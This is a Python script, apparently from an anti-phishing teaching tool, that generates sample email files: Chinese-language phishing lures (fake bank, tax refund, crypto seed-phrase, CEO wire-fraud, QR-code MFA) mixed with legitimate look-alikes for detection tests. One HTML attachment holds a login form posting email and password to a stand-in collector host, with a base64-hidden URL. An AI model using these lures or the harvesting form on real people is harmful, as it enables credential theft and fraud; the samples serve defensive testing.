"""產生內建示範郵件（虛構品牌與網域，僅供教學）。"""
from email.message import EmailMessage
from pathlib import Path

OUT = Path(__file__).resolve().parent.parent / "samples"
OUT.mkdir(exist_ok=True)


def make(name, *, frm, subject, text, html=None, reply_to=None, return_path=None, auth=None,
         received=None, attachment=None):
    m = EmailMessage()
    if received:
        m["Received"] = received
    if auth:
        m["Authentication-Results"] = auth
    if return_path:
        m["Return-Path"] = return_path
    m["From"] = frm
    m["To"] = "user@example.com"
    if reply_to:
        m["Reply-To"] = reply_to
    m["Subject"] = subject
    m["Date"] = "Mon, 07 Dec 2026 09:12:33 +0800"
    m["Message-ID"] = f"<{name}@demo.phishguard>"
    m.set_content(text)
    if html:
        m.add_alternative(html, subtype="html")
    if attachment:
        fn, data, mt = attachment
        m.add_attachment(data, maintype=mt[0], subtype=mt[1], filename=fn)
    (OUT / f"{name}.eml").write_bytes(bytes(m))


make("01_bank_login_phish",
     frm='"全球信託銀行 客服中心" <service@globaltrust-secure.top>',
     reply_to="verify-team@mail-collector.xyz",
     return_path="<bounce@mass-mailer-77.xyz>",
     received="from mass-mailer-77.xyz (unknown [185.220.101.45]) by mx.example.com with ESMTP id 4Abc; Mon, 07 Dec 2026 09:12:35 +0800",
     auth="mx.example.com; spf=fail (sender IP is 185.220.101.45) smtp.mailfrom=mass-mailer-77.xyz; "
          "dkim=fail (signature verification failed) header.d=globaltrust-secure.top; dmarc=fail (p=NONE) header.from=globaltrust-secure.top",
     subject="【重要通知】您的網路銀行帳戶已被凍結，請於24小時內完成驗證",
     text="親愛的客戶您好：\n系統偵測到您的帳戶有異常登入，帳戶已被暫時凍結。請立即點擊下方連結登入驗證您的帳戶，"
          "並更新密碼與信用卡資料，逾期帳戶將被停用。\nhttp://globaltrust-bank.secure-verify.top/login\n全球信託銀行 敬上",
     html='<p>親愛的客戶您好：</p><p>系統偵測到您的帳戶有<b>異常登入</b>，帳戶已被暫時凍結。請<b style="color:red">立即</b>點擊下方連結登入驗證您的帳戶，'
          '並更新密碼與信用卡資料，逾期帳戶將被停用。</p>'
          '<p><a href="http://globaltrust-bank.secure-verify.top/login?id=8812">https://www.globaltrustbank.com.tw/verify</a></p>'
          '<p>全球信託銀行 敬上</p>')

make("02_prize_scam",
     frm='"幸運抽獎活動中心" <notice@lucky-reward-center.xyz>',
     return_path="<notice@lucky-reward-center.xyz>",
     received="from smtp.lucky-reward-center.xyz ([45.95.169.12]) by mx.example.com; Mon, 07 Dec 2026 10:01:00 +0800",
     auth="mx.example.com; spf=softfail smtp.mailfrom=lucky-reward-center.xyz; dkim=none; dmarc=fail header.from=lucky-reward-center.xyz",
     subject="恭喜您中獎！點擊領取 iPhone 獎品",
     text="恭喜！您已被抽中為本月幸運得獎者，獲得最新智慧型手機一支。請於 48 小時內點擊連結填寫個人資料並支付 99 元運費領取獎品：\n"
          "http://lucky-reward-center.xyz/claim?u=7781\n限時活動，逾期視同放棄。")

make("03_delivery_attachment",
     frm='"Express Logistics" <noreply@express-parcel-notice.online>',
     return_path="<noreply@express-parcel-notice.online>",
     received="from relay.express-parcel-notice.online ([103.75.190.11]) by mx.example.com; Mon, 07 Dec 2026 11:20:00 +0800",
     auth="mx.example.com; spf=pass smtp.mailfrom=express-parcel-notice.online; dkim=pass header.d=express-parcel-notice.online; dmarc=none",
     subject="您的包裹配送失敗 - 請確認地址並補繳運費",
     text="您的包裹因地址不完整無法配送，請開啟附件中的配送單確認資料，或透過以下連結補繳 NT$35 運費：\nhttps://bit.ly/3xParcelFix\n"
          "若 24 小時內未處理，包裹將退回寄件人。",
     attachment=("配送單_Delivery_Form.html", b"<html><body><script>location='http://express-parcel-notice.online/pay'</script></body></html>", ("text", "html")))

make("04_legit_newsletter",
     frm='"Example Store" <news@example.com>',
     return_path="<bounce@example.com>",
     received="from mail.example.com (mail.example.com [93.184.216.34]) by mx.example.com; Mon, 07 Dec 2026 08:00:00 +0800",
     auth="mx.example.com; spf=pass smtp.mailfrom=example.com; dkim=pass header.d=example.com; dmarc=pass (p=REJECT) header.from=example.com",
     subject="Example Store 十二月電子報",
     text="您好，這是本月的商品資訊與門市活動整理。詳細內容請見官網：https://www.example.com/news/2026-12\n如不想再收到電子報，可在官網會員中心取消訂閱。")

# ---- 更多情境：測試不同攻擊手法與「容易誤判」的正常信 ----
make("05_account_suspension",
     frm='"Mail Admin" <admin@mailbox-quota-alert.site>',
     subject="信箱容量已滿 98%，您的帳號將於今日停用",
     text="您的電子信箱儲存空間即將用盡，系統將於今天 23:59 停用帳號並刪除所有郵件。\n"
          "請立即登入以下頁面驗證帳號並免費擴充容量：\nhttp://mailbox-quota-alert.site/webmail/login.php\n系統管理員")

make("06_crypto_airdrop",
     frm='"Wallet Rewards" <airdrop@wallet-claim-bonus.click>',
     return_path="<airdrop@wallet-claim-bonus.click>",
     auth="mx.example.com; spf=none smtp.mailfrom=wallet-claim-bonus.click; dkim=none; dmarc=none",
     subject="您有 2,500 USDT 空投尚未領取",
     text="恭喜！您的錢包地址符合本期空投資格，可領取 2,500 USDT。請連結 MetaMask 錢包並輸入助記詞完成驗證：\n"
          "https://wallet-claim-bonus.click/connect\n72 小時內未領取將自動失效。")

make("07_ceo_wire_transfer",
     frm='"陳總經理" <ceo.chen@examp1e-corp.com>',
     reply_to="ceo.chen.office@gmail-secure-mail.com",
     auth="mx.example.com; spf=pass smtp.mailfrom=examp1e-corp.com; dkim=none; dmarc=none",
     subject="急件：今天下班前請匯款給新供應商",
     text="你好，我正在開會不方便接電話。今天下班前請先匯款 NT$480,000 給新的供應商，帳戶資料如下，"
          "匯款完成後回信告訴我，這件事請先不要跟其他人說。\n銀行：某某銀行\n戶名：Global Trade Ltd.\n陳總")

make("08_tax_refund",
     frm='"財政部稅務入口網" <refund@etax-refund-tw.cc>',
     return_path="<bounce@bulk-sender-88.cc>",
     auth="mx.example.com; spf=fail smtp.mailfrom=bulk-sender-88.cc; dkim=none; dmarc=fail header.from=etax-refund-tw.cc",
     subject="【退稅通知】您有一筆 NT$3,268 綜所稅退稅尚未領取",
     text="經系統核算，您有一筆綜合所得稅退稅款尚未領取。請於 3 日內點擊下方連結填寫身分證字號與銀行帳戶，以便退款入帳：\n"
          "https://tinyurl.com/etax-refund-2026\n逾期未辦理將視同放棄。")

make("09_legit_password_reset",
     frm='"Example 帳號中心" <no-reply@example.com>',
     return_path="<bounce@example.com>",
     received="from mail.example.com (mail.example.com [93.184.216.34]) by mx.example.com; Mon, 07 Dec 2026 14:02:00 +0800",
     auth="mx.example.com; spf=pass smtp.mailfrom=example.com; dkim=pass header.d=example.com; dmarc=pass (p=REJECT) header.from=example.com",
     subject="您剛才申請了密碼重設",
     text="我們收到你在 14:01 從 Example 網站送出的密碼重設申請。若是你本人操作，請在 30 分鐘內透過以下連結設定新密碼：\n"
          "https://accounts.example.com/reset?token=6f1c2a\n如果不是你本人申請，可以忽略這封信，你的密碼不會被更改。")

make("10_legit_order_confirmation",
     frm='"Example Shop" <order@example.org>',
     return_path="<bounce@example.org>",
     received="from smtp.example.org (smtp.example.org [93.184.215.14]) by mx.example.com; Mon, 07 Dec 2026 15:30:00 +0800",
     auth="mx.example.com; spf=pass smtp.mailfrom=example.org; dkim=pass header.d=example.org; dmarc=pass (p=QUARANTINE) header.from=example.org",
     subject="訂單 #20261207-0042 已成立",
     text="感謝您的訂購！訂單編號 20261207-0042，金額 NT$1,280，已使用信用卡付款成功，預計 12/10 送達。\n"
          "訂單明細：https://www.example.org/orders/20261207-0042\n如有問題請透過官網客服中心聯繫我們。")

make("11_legit_school_notice",
     frm='"教務處" <academic@example.net>',
     return_path="<academic@example.net>",
     received="from mail.example.net (mail.example.net [93.184.216.50]) by mx.example.com; Mon, 07 Dec 2026 09:00:00 +0800",
     auth="mx.example.com; spf=pass smtp.mailfrom=example.net; dkim=pass header.d=example.net; dmarc=pass header.from=example.net",
     subject="期末考試時間表公告",
     text="各位同學好：\n本學期期末考將於 1/5 至 1/9 舉行，考場與時間表已公告於校務系統：https://portal.example.net/exam\n請同學提早確認，祝考試順利。\n教務處")

print("samples written to", OUT)


# ---- 12/17 新增：QR Code 釣魚、偽裝副檔名的 HTML 附件（主要功能補強，見反思文件 3-11） ----
def make_related(name, *, frm, subject, text, html, image_png, auth, return_path):
    m = EmailMessage()
    m["Authentication-Results"] = auth
    m["Return-Path"] = return_path
    m["From"] = frm
    m["To"] = "user@example.com"
    m["Subject"] = subject
    m["Date"] = "Thu, 17 Dec 2026 08:40:12 +0800"
    m["Message-ID"] = f"<{name}@demo.phishguard>"
    m.set_content(text)
    m.add_alternative(html, subtype="html")
    m.get_payload()[1].add_related(image_png, maintype="image", subtype="png", cid="<qr1>")
    (OUT / f"{name}.eml").write_bytes(bytes(m))


make_related("12_qr_code_mfa",
             frm='"IT 帳戶安全中心" <security@it-account-center.top>',
             return_path="<bounce@it-account-center.top>",
             auth="mx.example.com; spf=softfail smtp.mailfrom=it-account-center.top; dkim=none; dmarc=fail header.from=it-account-center.top",
             subject="【緊急】您的多重驗證 (MFA) 將於 24 小時內失效",
             text="您好，您的公司信箱多重驗證即將失效。請立即用手機掃描信中的 QR Code 重新驗證，否則帳號將被停用。",
             html='<p>您好，您的公司信箱多重驗證即將失效。</p><p>請<b>立即</b>用手機掃描下方 QR Code 重新驗證，否則帳號將被停用。</p>'
                  '<img src="cid:qr1" width="320"><p>IT 帳戶安全中心</p>',
             image_png=(Path(__file__).resolve().parent / "assets" / "qr_demo.png").read_bytes())

make("13_html_attachment_login",
     frm='"DocuSign 電子簽署" <sign@docusign-notice.cc>',
     return_path="<mailer@bulk-send-24.xyz>",
     auth="mx.example.com; spf=fail smtp.mailfrom=bulk-send-24.xyz; dkim=none; dmarc=fail header.from=docusign-notice.cc",
     subject="您有一份合約待簽署（請於今日完成）",
     text="您好，附件為需要您簽署的合約，請開啟附件並登入以檢視文件。",
     attachment=("合約_待簽署.pdf.html",
                 b'<html><body><h3>DocuSign</h3><form action="https://collect.bulk-send-24.xyz/p" method="post">'
                 b'Email <input name="e"> Password <input type="password" name="p"><button>View document</button></form>'
                 b'<script>var u=atob("aHR0cHM6Ly9jb2xsZWN0LmJ1bGstc2VuZC0yNC54eXo=");</script></body></html>',
                 ("text", "html")))
